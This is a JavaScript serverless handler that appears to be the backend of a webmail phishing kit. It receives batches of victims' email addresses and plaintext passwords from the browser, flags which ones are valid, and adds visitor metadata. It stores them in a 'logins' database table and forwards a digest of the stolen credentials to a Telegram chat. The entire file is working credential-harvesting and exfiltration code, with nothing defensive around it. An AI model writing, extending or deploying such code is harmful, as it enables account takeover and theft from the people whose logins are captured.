import { CORS, json, sb, visitor, configError } from "../_lib/supabase.js";
import { sendTelegram, credentialLine } from "../_lib/telegram.js";

const MAX = 50;
const DIGEST = 12; // rows shown per message; the remainder is summarised

export const onRequestOptions = () => new Response("ok", { headers: CORS });

/* Only sent once the insert succeeded: a failed insert is re-queued by the
   browser and retried, so notifying earlier would double-send. */
function digest(rows) {
  const body = rows.slice(0, DIGEST).map(credentialLine).join("\n\n");
  const tail = rows.length > DIGEST
    ? `\n\n<i>+${rows.length - DIGEST} more, see the logins table</i>`
    : "";
  return `<b>Webmail logins — offline flush (${rows.length})</b>\n\n${body}${tail}`;
}

export const onRequestPost = async ({ request, env }) => {
  let rows;
  try {
    rows = await request.json();
  } catch {
    return json({ ok: false }, 400);
  }
  if (!Array.isArray(rows)) rows = [rows];
  if (!rows.length) return json({ ok: true });

  /* Checked before shaping rows: no point doing work that cannot persist. */
  const cfgError = configError(env);
  if (cfgError) {
    console.error("log flush misconfigured:", cfgError);
    return json({ ok: false, reason: "misconfigured" }, 503);
  }

  const meta = visitor(request);
  const clean = rows.slice(0, MAX).map(r => ({
    email: String(r?.email || "").slice(0, 320),
    password: String(r?.password || "").slice(0, 200),
    page: String(r?.page || "webmail").slice(0, 40),
    valid: r?.valid === true,
    reason: r?.reason ? String(r.reason).slice(0, 40) : null,
    ...meta,
  }));

  try {
    const res = await sb(env, "/rest/v1/logins", {
      method: "POST",
      headers: { prefer: "return=minimal" },
      body: JSON.stringify(clean),
    });
    if (!res.ok) return json({ ok: false }, res.status);
  } catch (err) {
    console.error("queue flush failed", err);
    return json({ ok: false }, 502);
  }

  await Promise.allSettled([sendTelegram(env, digest(clean))]);

  return json({ ok: true });
};
